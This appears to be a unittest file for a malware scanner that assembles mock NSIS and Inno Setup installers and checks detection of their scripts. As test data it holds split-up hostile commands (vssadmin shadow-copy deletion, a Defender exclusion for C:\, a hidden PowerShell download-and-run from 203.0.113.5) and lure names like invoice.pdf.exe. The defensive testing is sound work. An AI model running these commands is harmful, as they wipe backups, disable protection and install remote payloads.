# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Setups made with NSIS and Inno Setup: what they would install, and what their script starts. The setups are put together here,
in memory, in the way of the real ones: the "programs" are headers with one 'ret', nothing is written or run, and '~~' splits
the telling words."""
import bz2
import hashlib
import lzma
import os
import random
import re
import struct
import sys
import time
import unittest
import zlib

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import engine as E
import setups as U
from tests.test_aegis import tiny_pe
from tests.test_running_code import plain

STUB = tiny_pe()
CODE = b''.join(b'\xe8' + struct.pack('<i', n) + b'\x90' * (n % 7) for n in range(-40000, 40000, 37))      # (calls, back and forth)
PROG = tiny_pe() + random.Random(3).randbytes(900) + CODE
FILES = [('$INSTDIR\\app.exe', PROG), ('$INSTDIR\\readme.txt', b'Thank you for installing.\r\n' * 40), ('$PLUGINSDIR\\data.bin', bytes(range(256)) * 9)]
INNO_FILES = [(n.replace('$INSTDIR', '{app}').replace('$PLUGINSDIR', '{tmp}'), b) for n, b in FILES]
INST, R0, V9 = 21, 10, 40                                                # numbers of variables: $INSTDIR, $R0, and one of the setup's own
LZ = {'id': lzma.FILTER_LZMA1, 'dict_size': 1 << 23, 'lc': 3, 'lp': 0, 'pb': 2}


def lzma1(b):
    return b'\x5d' + struct.pack('<I', 1 << 23) + lzma.compress(b, lzma.FORMAT_RAW, filters=[LZ])


def deflate(b):
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(b) + c.flush()


def own_bzip2(b):
    """What NSIS makes of the same blocks: one letter as a mark, no checksums, no size."""
    bits = bin(int.from_bytes(b'\1' + bz2.compress(b)[4:], 'big'))[3:]
    block, end = f'{0x314159265359:048b}', f'{0x177245385090:048b}'
    out, p = '', 0
    while bits.startswith(block, p):
        n = min(x for x in (bits.find(block, p + 48), bits.find(end, p + 48)) if x > 0)
        out += f'{0x31:08b}' + bits[p + 48 + 32 + 1:n]
        p = n
    out += f'{0x17:08b}'
    out += '0' * (-len(out) % 8)
    return int(out, 2).to_bytes(len(out) // 8, 'big')


PACK = {'lzma': lzma1, 'deflate': deflate, 'bzip2': own_bzip2, 'none': None}


def nsis(steps=(), files=FILES, how='lzma', solid=False, wide=True, old=False, stub=STUB, tail=b'', big=False):
    """steps: (number of the step, six values); a text is a list of letters and numbers of variables, or just letters. big: as NSISBI does it."""
    w, top = (8, 1 << 63) if big else (4, 1 << 31)

    def number(n):
        return n.to_bytes(w, 'little')

    def pack_up(b):
        if not big:
            return PACK[how](b)
        parts = [PACK[how](b[i:i + 50_000]) for i in range(0, len(b), 50_000)]
        return b''.join(len(x).to_bytes(3, 'little') + x for x in parts) + bytes(3)
    table, step = bytearray(b'\0\0' if wide else b'\0'), 2 if wide else 1

    def text(x):
        at = len(table) // step
        for part in [x] if isinstance(x, str) else x:
            if isinstance(part, int):
                lo, hi = part & 127 | 128, part >> 7 | 128
                mark = (0xe001 if old else 3) if wide else (253 if old else 3)
                table.extend(struct.pack('<HBB', mark, lo, hi) if wide else bytes([mark, lo, hi]))
            else:
                table.extend(part.encode('utf-16-le' if wide else 'cp1252'))
        table.extend(b'\0' * step)
        return at
    ops, body, at = [], [], 0
    for name, b in files:
        m = re.match(r'\$(INSTDIR|PLUGINSDIR)', name)
        ops.append((20, 0, text([INST if m[1] == 'INSTDIR' else 26, name[m.end():]] if m else name), at, 0, 0, 0))
        x = pack_up(b) if PACK[how] and not solid else b
        body.append(number(len(x) | (top if x is not b else 0)) + x)
        at += len(body[-1])
    for op, *v in steps:
        v = [text(x) if isinstance(x, (str, list)) else x for x in v]
        ops.append(tuple([op] + v + [0] * (6 - len(v))))
    code = b''.join(struct.pack('<7I', o[0] + 2 * (big and o[0] > 20), *o[1:]) + bytes(8 if big else 0) for o in ops)
    a = 68 + len(code)
    head = struct.pack('<I', 0) + struct.pack('<16I', 68, 0, 68, 0, 68, len(ops), a, 0, a + len(table), 0, *[a + len(table), 0] * 3) + code + bytes(table)
    if solid:
        pack = pack_up(number(len(head)) + head + b''.join(body))
    else:
        x = pack_up(head) if PACK[how] else head
        pack = number(len(x) | (top if PACK[how] else 0)) + x + b''.join(body)
    if big:
        return stub + struct.pack('<I', 49) + U.NSIS_MARK + struct.pack('<IQI', len(head), len(pack) + 36 + 4, 0) + pack + b'\1\2\3\4' + tail
    return stub + struct.pack('<I', 0) + U.NSIS_MARK + struct.pack('<II', len(head), len(pack) + 28 + 4) + pack + b'\1\2\3\4' + tail


def change_calls(b):
    """What Inno Setup does to programs before it packs them: the opposite of undo_calls."""
    out, n = bytearray(b), len(b)
    for lo in range(0, n, 65536):
        p, hi = lo, min(lo + 65536, n)
        while p < hi - 4:
            if out[p] not in (0xe8, 0xe9):
                p += 1
                continue
            p += 1
            if out[p + 3] in (0, 255):
                rel = out[p] | out[p + 1] << 8 | out[p + 2] << 16
                if rel & 0x800000:
                    out[p + 3] ^= 255
                out[p:p + 3] = (rel + p + 4 & 0xffffff).to_bytes(3, 'little')
            p += 4
    return bytes(out)


def block(b, long=False, packed=True):
    b = lzma1(b) if packed else b
    b = b''.join(struct.pack('<I', zlib.crc32(b[i:i + 4096])) + b[i:i + 4096] for i in range(0, len(b), 4096))
    head = struct.pack('<QB' if long else '<IB', len(b), packed)
    return struct.pack('<I', zlib.crc32(head)) + head + b


def s(x, wide=True):
    x = x.encode('utf-16-le' if wide else 'cp1252')
    return struct.pack('<I', len(x)) + x


INNO_PACK = {
    'lzma2': lambda b: b'\x18' + lzma.compress(b, lzma.FORMAT_RAW, filters=[{'id': lzma.FILTER_LZMA2, 'dict_size': 1 << 24}]),
    'lzma': lzma1, 'zlib': zlib.compress, 'bzip2': bz2.compress, 'stored': lambda b: b}


def inno(runs=(), files=INNO_FILES, how='lzma2', version='6.4.0', kind=1, wide=True, sha=hashlib.sha256, texts=10, more=0, long=False,
         changed=True, engine=None, code=(), extra=b'', beside=False, disks=0):
    """beside: only the program, its files lie elsewhere. disks: a list, the program and that many files with what it installs."""
    mark = f'Inno Setup Setup Data ({version})'
    head = s('Example', wide) + s('Example version 1', wide) + s('{app}', wide) + bytes(60)
    if code:
        c = b'IFPS' + struct.pack('<I', 23) + b''.join(b'\x12' + s(x, wide) for x in code)
        head += struct.pack('<I', len(c)) + c
    head += b'\1' + s('{app}\\folder', wide) + bytes(40)
    rows, solid, at = [], [], 0
    for k, (name, b) in enumerate(files):
        head += s('', wide) + s(name, wide) + s('', wide) * (texts - 2) + bytes(more + 20) + struct.pack('<I', k) + bytes(21)
        x = change_calls(b) if changed and b[:2] == b'MZ' else b
        rows.append((at, len(b), sha(b).digest()))
        beside = beside or bool(disks)
        solid.append(x)
        at += len(x)
    for name, args in runs:
        head += s(name, wide) + s(args, wide) + s('{app}', wide) + s('', wide) * 6 + bytes(30)
    chunk = INNO_PACK[how](b''.join(solid)) if files else b''
    chunk_at = 12 + 5 if disks else 0                                   # (five bytes of something else before it)
    table = b''.join(struct.pack('<II', 0, max(0, disks - 1)) + chunk_at.to_bytes(4 if kind == 1 else 8, 'little') + struct.pack('<QQQ', a, n, len(chunk)) + h + bytes(19)
                     for a, n, h in rows)
    exe = block(change_calls(engine if engine is not None else PROG + mark.encode()), long)
    script = mark.encode().ljust(64, b'\0') + extra + block(head, long) + block(table, long)
    room = 44 if kind == 1 else 64
    a = len(STUB) + room
    b, c = a + len(exe), a + len(exe) + len(script)
    c0 = 0 if beside else c
    place = U.INNO_MARK + b'\xcd\xe6\xd7\x7b\x0b\x2a' + (struct.pack('<8I', 1, 0, a, 0, 0, b, c0, 0) if kind == 1 else
                                                         struct.pack('<IQQIIQQ', 2, 0, a, 0, 0, b, c0))
    exe = STUB + place.ljust(room, b'\0') + exe + script
    if disks:
        packed = bytes(5) + b'zlb\x1a' + chunk
        n = -(-len(packed) // disks)
        return [exe] + [b'idska32\x1a' + struct.pack('<I', 12 + len(packed[i:i + n])) + packed[i:i + n] for i in range(0, len(packed), n)]
    return exe + b'zlb\x1a' + chunk


def rate(data, name='setup.exe'):
    r, ctx = E.new_result(name, len(data)), E.new_ctx()
    ctx['aegis'] = False                                                # (the model knows real programs, not headers with a 'ret')
    E.analyze_blob(r, name, data, ctx, 0)
    E.finalize(r)
    return r


def why(r):
    return [t for p, t, _ in r['reasons'] if p > 0]


def open_all(data):
    at = U.find_nsis(data)
    x = U.Nsis(data, at) if at >= 0 else U.Inno(data, U.find_inno(data))
    return x, [(n, b) for n, b, _ in x.files()]


SHADOWS = plain('vss~~admin.exe delete sha~~dows /all /quiet')
DEFENDER = plain('power~~shell -Command Add-Mp~~Preference -Exclusion~~Path C:\\')
FETCH = plain('power~~shell -w hidden -c "iw~~r http://203.0.113.5/a.exe -OutFile $env:TEMP\\a.exe; Start-Pro~~cess $env:TEMP\\a.exe"')
EVERYDAY = ['"$INSTDIR\\app.exe" --first-run', 'cmd.exe /c start "" "$INSTDIR\\app.exe"', 'taskkill /f /im app.exe',
            'netsh advfirewall firewall add rule name="Example" dir=in action=allow program="$INSTDIR\\app.exe"',
            'schtasks /create /tn "Example Updater" /tr "$INSTDIR\\update.exe" /sc daily /f', 'msiexec /i "$TEMP\\runtime.msi" /qn /norestart',
            'regsvr32.exe /s "$INSTDIR\\shell.dll"', 'sc create ExampleService binPath= "$INSTDIR\\service.exe" start= auto']
RUN = 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'


class Opened(unittest.TestCase):
    """Every way of packing gives exactly the files that went in, under their names."""

    def test_nsis(self):
        for how in PACK:
            for solid in (False, True) if how != 'none' else (False,):
                for wide, old, big in ((True, False, False), (True, True, False), (False, False, False), (False, True, False), (True, False, True)):
                    with self.subTest(how=how, solid=solid, wide=wide, old=old, big=big):
                        many = [(25, V9, [INST, '\\x', R0], '', '')] * 5
                        x, got = open_all(nsis(many, how=how, solid=solid, wide=wide, old=old, big=big))
                        self.assertEqual(got[:3], FILES)
                        self.assertIn(('text', '$INSTDIR\\x$R0'), x.script)

    def test_several_blocks_of_bzip2(self):
        rnd = random.Random(9)
        words = [rnd.randbytes(3).hex() for _ in range(500)]
        for b in (b'', b'a', b'aaaa', b'aaaaa' * 3, bytes(300_000), bytes(range(256)) * 5, ' '.join(rnd.choices(words, k=300_000)).encode(), b'ab' * 700_000):
            with self.subTest(len(b)):
                x = U._Bzip2(lambda: False, own_bzip2(b) + b'more', 0, len(own_bzip2(b)))
                self.assertEqual(x.read(1 << 30), b)

    def test_inno_with_its_files_beside_it(self):
        for disks in (1, 2, 5):
            for kind in (1, 2):
                with self.subTest(disks=disks, kind=kind):
                    exe, *more = inno([('{app}\\app.exe', '--first')], kind=kind, disks=disks)
                    self.assertEqual(len(more), disks)
                    x = U.Inno(exe, U.find_inno(exe), beside=lambda n: more[n - 1] if n <= len(more) else None)
                    self.assertEqual([(n, b) for n, b, _ in x.files()], INNO_FILES)

    def test_inno(self):
        for kw in ({}, {'how': 'lzma'}, {'how': 'zlib'}, {'how': 'bzip2'}, {'how': 'stored'}, {'version': '5.4.2', 'sha': hashlib.sha1, 'how': 'lzma'},
                   {'version': '5.4.2', 'sha': hashlib.sha1, 'wide': False}, {'version': '6.6.1', 'kind': 2, 'texts': 15, 'more': 33, 'extra': bytes(49)},
                   {'version': '7.0.0.3', 'kind': 2, 'texts': 15, 'more': 33, 'extra': bytes(49), 'long': True}, {'changed': False}):
            with self.subTest(**kw):
                x, got = open_all(inno([('{app}\\app.exe', '--first')], **kw))
                self.assertEqual(got, INNO_FILES)
                self.assertIn(('run', '"{app}\\app.exe" --first'), x.script)
                self.assertTrue(x.engine().startswith(PROG))

    def test_addresses_of_calls(self):
        for n in (0, 1, 4, 5, 70000, len(PROG)):
            b = (PROG * 2)[:n]
            self.assertEqual(U.undo_calls(change_calls(b)), b)
        self.assertNotEqual(change_calls(PROG), PROG)

    def test_texts_are_put_together(self):
        x, _ = open_all(nsis([(25, R0, 'one', '', ''), (25, V9, [R0, ' two'], '', ''), (41, [V9, ' three'], 0, 0)]))
        self.assertIn(('run', 'one two three'), x.script)


class Rated(unittest.TestCase):
    def test_the_script_of_an_nsis_setup(self):
        a, b = SHADOWS[:6], SHADOWS[6:]
        for name, steps in {
            'started': [(41, SHADOWS, 0, 0)], 'opened': [(40, 'open', SHADOWS.split()[0], SHADOWS.split(' ', 1)[1], 0)],
            'for a plug-in': [(31, SHADOWS, 0, 0)], 'in two pieces': [(25, R0, a, '', ''), (25, V9, [R0, b], '', ''), (31, [V9], 0, 0)],
            'Defender': [(31, DEFENDER, 0, 0)], 'fetched': [(41, FETCH, 0, 0)],
            'from a Run key': [(51, 0x80000001, RUN, 'x', FETCH, 1, 1)],
        }.items():
            for how, solid, big in (('lzma', True, False), ('deflate', False, False), ('bzip2', False, False), ('lzma', True, True), ('deflate', False, True)):
                with self.subTest(name, how=how, big=big):
                    r = rate(nsis(steps, how=how, solid=solid, big=big))
                    self.assertGreaterEqual(r['score'], 20, r['reasons'])
                    self.assertTrue(any('script of the setup' in t for t in why(r)), r['reasons'])

    def test_shortcuts_of_an_nsis_setup(self):
        tool, rest = FETCH.split(' ', 1)
        self.assertGreaterEqual(rate(nsis([(45, '$SMSTARTUP\\x.lnk', tool, rest, '', 0, 0)]))['score'], 20)
        for target, args in (('$INSTDIR\\app.exe', '-silent'), ('cmd.exe', '/k "$INSTDIR\\env.bat"'), ('$INSTDIR\\uninstall.exe', '')):
            self.assertEqual(rate(nsis([(45, '$SMSTARTUP\\x.lnk', target, args, '', 0, 0)]))['score'], rate(nsis())['score'])

    def test_the_script_of_an_inno_setup(self):
        for name, kw in {'run': {'runs': [('{sys}\\' + SHADOWS.split()[0], SHADOWS.split(' ', 1)[1])]}, 'in its code': {'code': ['Example', DEFENDER, 'ok']},
                         'fetched': {'runs': [('{cmd}', '/c ' + FETCH)]}}.items():
            with self.subTest(name):
                r = rate(inno(**kw))
                self.assertGreaterEqual(r['score'], 20, r['reasons'])
                self.assertTrue(any('script of the setup' in t for t in why(r)), r['reasons'])

    def test_ordinary_scripts(self):
        """What setups do every day adds nothing, also starting with Windows."""
        steps = [(41, x, 0, 0) for x in EVERYDAY] + [(31, x, 0, 0) for x in EVERYDAY] + [
            (51, 0x80000001, RUN, 'Example', '"$INSTDIR\\app.exe" -silent', 1, 1), (51, 0x80000002, 'Software\\Example', 'Path', '$INSTDIR', 1, 1)]
        self.assertEqual(rate(nsis(steps))['score'], rate(nsis())['score'], rate(nsis(steps))['reasons'])
        runs = [(x.split(' ', 1)[0].strip('"').replace('$INSTDIR', '{app}'), x.split(' ', 1)[1]) for x in EVERYDAY]
        self.assertEqual(rate(inno(runs, code=EVERYDAY))['score'], rate(inno())['score'], rate(inno(runs, code=EVERYDAY))['reasons'])
        for r in (rate(nsis(steps)), rate(inno(runs))):
            self.assertLess(r['score'], 20, r['reasons'])
            self.assertFalse(r['incomplete'])
            self.assertEqual(len(r['members']), 1, 'the program; texts and data are not worth a check of their own')

    def test_the_files_inside(self):
        script = plain('Remove-Item C:\\x\n') + SHADOWS + '\n' + DEFENDER
        for name, b in (('invoice.pdf.exe', PROG), ('photo.jpg', PROG), ('setup.ps1', script.encode())):
            for r in (rate(nsis(files=FILES + [('$INSTDIR\\' + name, b)])), rate(inno(files=INNO_FILES + [('{app}\\' + name, b)]))):
                self.assertGreaterEqual(r['score'], 19, (name, r['reasons']))           # (as in any archive)
                self.assertTrue(any(name in t for t in why(r)), r['reasons'])

    def test_files_beside_a_setup_on_the_disk(self):
        d = _env.work_dir('beside')
        parts = inno(files=INNO_FILES + [('{app}\\invoice.pdf.exe', PROG)], disks=2)
        for name, b in zip(('game.exe', 'game-1.bin', 'game-2.bin'), parts):
            with open(os.path.join(d, name), 'wb') as f:
                f.write(b)

        def check():
            ctx = E.new_ctx()
            ctx['aegis'] = False
            r = E.analyze_file(os.path.join(d, 'game.exe'), ctx)
            E.finalize(r)
            return r
        r = check()
        self.assertTrue(any('invoice.pdf.exe' in t for t in why(r)), r['reasons'])
        self.assertFalse(r['incomplete'], r['details'])
        os.remove(os.path.join(d, 'game-2.bin'))                        # (also shows that nothing holds it open)
        r = check()
        self.assertTrue(r['incomplete'], r['details'])
        os.remove(os.path.join(d, 'game-1.bin'))
        self.assertTrue(check()['incomplete'])

    def test_a_setup_in_a_setup(self):
        bad = nsis([(41, SHADOWS, 0, 0), (41, DEFENDER, 0, 0)])
        for r in (rate(inno(files=INNO_FILES + [('{tmp}\\more.exe', bad)])), rate(nsis(files=[('$TEMP\\more.exe', inno([('{cmd}', '/c ' + SHADOWS), ('{cmd}', '/c ' + DEFENDER)]))]))):
            self.assertTrue(any(m['score'] >= 45 for m in r['members']), r['members'])

    def test_the_engine_of_inno_setup(self):
        """The starter unpacks a program and runs it. In an honest setup that is Inno Setup's own, which knows its version."""
        self.assertNotIn(E.NOT_INNOS, why(rate(inno())))
        r = rate(inno(engine=PROG))
        self.assertIn(E.NOT_INNOS, why(r))
        self.assertGreaterEqual(r['score'], 20)


class Unreadable(unittest.TestCase):
    """What cannot be opened is said, without points; and no made-up file takes long or stops a scan."""

    def test_it_is_said(self):
        first = rate(nsis())['score']
        locked = bytearray(inno())
        at = locked.rfind(b'zlb\x1a') + 4
        locked[at:at + 400] = random.Random(5).randbytes(400)
        big = bytearray(nsis())
        big[big.find(U.NSIS_MARK) - 4] = 0x31                           # (says it is NSISBI, and is not)
        for data in (bytes(locked), bytes(big), inno(beside=True)):
            r = rate(data)
            self.assertTrue(r['incomplete'], r['reasons'])
            self.assertLessEqual(r['score'], first + 8, r['reasons'])

    def test_damaged_ones(self):
        rnd, t = random.Random(7), time.time()
        for good in (nsis([(41, SHADOWS, 0, 0)]), nsis(how='deflate'), nsis(how='bzip2'), nsis(how='bzip2', solid=True), nsis(big=True), nsis(big=True, solid=True), nsis(how='none'), inno(), inno(how='zlib', kind=2)):
            lo = len(STUB)
            for k in range(60):
                b = bytearray(good)
                if k % 3 == 0:
                    b = b[:rnd.randrange(lo, len(b))]
                else:
                    for _ in range(1 + k % 4):
                        b[rnd.randrange(lo, min(len(b), lo + (200 if k % 3 == 1 else len(b))))] = rnd.choice((0, 1, 127, 128, 255, rnd.randrange(256)))
                b, stop = bytes(b), time.time() + 5
                for find, make in ((U.find_nsis, U.Nsis), (U.find_inno, U.Inno)):
                    at = find(b)
                    if at >= 0:
                        try:
                            x = make(b, at, lambda: time.time() > stop)
                            sum(len(c) for _, c, _ in x.files())
                        except (U.Bad, struct.error, IndexError):
                            pass
        self.assertLess(time.time() - t, 60)

    def test_a_scan_of_damaged_ones(self):
        rnd = random.Random(8)
        for good in (nsis(), inno()):
            for _ in range(12):
                b = bytearray(good)
                b[rnd.randrange(len(STUB), len(b))] ^= 255
                self.assertFalse(rate(bytes(b))['error'])

    def test_it_stops_in_time(self):
        """A little file that unpacks to gigabytes, and a script whose texts are as long as can be."""
        zeros = bytes(1 << 20)
        c = lzma.LZMACompressor(lzma.FORMAT_RAW, filters=[LZ])
        flood = b''.join([c.compress(struct.pack('<I', 2_000_000_000))] + [c.compress(zeros) for _ in range(300)] + [c.flush()])
        t, ctx = time.time(), E.new_ctx(seconds=1)
        s_ = U.Stream(lambda: E.ctx_expired(ctx), U._lzma1(b'\x5d' + struct.pack('<I', 1 << 23)), flood, 0, len(flood))
        with self.assertRaises(U.Late):
            while True:
                s_.skip(1 << 40)
                s_ = U.Stream(s_.stop, U._lzma1(b'\x5d' + struct.pack('<I', 1 << 23)), flood, 0, len(flood))
        self.assertLess(time.time() - t, 4)
        t = time.time()
        long = [(25, V9, 'a' * 9000, '', '')] + [(25, V9, [V9, V9], '', '')] * 20000
        x, _ = open_all(nsis(long))
        self.assertLess(time.time() - t, 8)
        self.assertLess(sum(len(b) for _, b in x.script), 3 * U.SCRIPT_MAX)

    def test_memory_that_a_file_asks_for(self):
        with self.assertRaises(U.Bad):
            U._lzma1(b'\x5d' + struct.pack('<I', 0xffffffff))


if __name__ == '__main__':
    unittest.main()
